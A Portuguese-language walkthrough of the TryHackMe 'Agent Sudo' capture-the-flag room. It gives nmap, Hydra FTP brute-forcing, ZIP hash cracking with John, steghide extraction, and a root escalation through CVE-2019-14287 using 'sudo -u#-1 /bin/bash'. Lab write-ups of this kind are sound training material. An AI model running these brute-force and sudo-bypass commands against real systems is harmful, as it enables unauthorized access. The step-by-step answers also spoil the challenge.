# Agent Sudo

[Sala na TryHackMe](https://tryhackme.com/room/agentsudoctf) · Challenge · HTTP, FTP, esteganografia e sudo

## Reconhecimento e agente

Inicie apenas a Lab Machine e conecte a Kali local à VPN da mesma região. Varra o IP da sala com `nmap -Pn -sC -sV <IP>` e anote as portas abertas. A página HTTP sugere que a resposta varia conforme o cabeçalho `User-Agent`. Use `curl -A '<LETRA>' http://<IP>/` com as letras do alfabeto para localizar a página secreta e identificar o primeiro agente.

## FTP e arquivos ocultos

Com o nome encontrado, teste uma wordlist apenas para essa conta FTP no alvo da sala:

```bash
hydra -l <AGENTE> -P /usr/share/wordlists/rockyou.txt <IP> ftp
```

Entre no FTP e baixe o bilhete e as imagens. O bilhete indica que uma senha foi escondida em uma foto. Examine os arquivos com `file` e `binwalk`: um PNG contém um ZIP anexado. Extraia o arquivo, obtenha seu hash e teste a senha com John:

```bash
binwalk -e cutie.png
zip2john <ZIP_EXTRAIDO> > zip.hash
john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
john --show zip.hash
```

O texto dentro do ZIP inclui uma sequência Base64. Decodifique-a para obter a frase usada no JPEG:

```bash
printf '%s' '<TEXTO_BASE64>' | base64 -d
steghide extract -sf cute-alien.jpg
```

Leia o arquivo extraído pelo `steghide`. Ele identifica o segundo agente e sua senha SSH. Entre por `ssh <AGENTE>@<IP>` e leia a flag do usuário. Há também uma foto no diretório do usuário: faça uma busca reversa da imagem para nomear o incidente histórico pedido pela sala.

## Elevação de privilégios

Na sessão SSH, execute `sudo -l` e `sudo --version`. A regra permite `/bin/bash` como usuários diferentes de root, e a versão do sudo da sala é vulnerável à **CVE-2019-14287**. Confirme os pré-requisitos antes de testar o desvio do UID excluído:

```bash
sudo -u#-1 /bin/bash
whoami
```

Leia `/root/root.txt` e o nome de Agent R na mensagem final. Envie as respostas individualmente, confirme 100% na sala e encerre a Lab Machine.

## Referência complementar

- [Análise técnica de Agent Sudo](https://medium.com/@sagedahmed077/agent-sudo-thm-walkthrough-b65ea624a3bb) — detalha a cadeia entre User-Agent, FTP, binwalk, steghide e sudo.
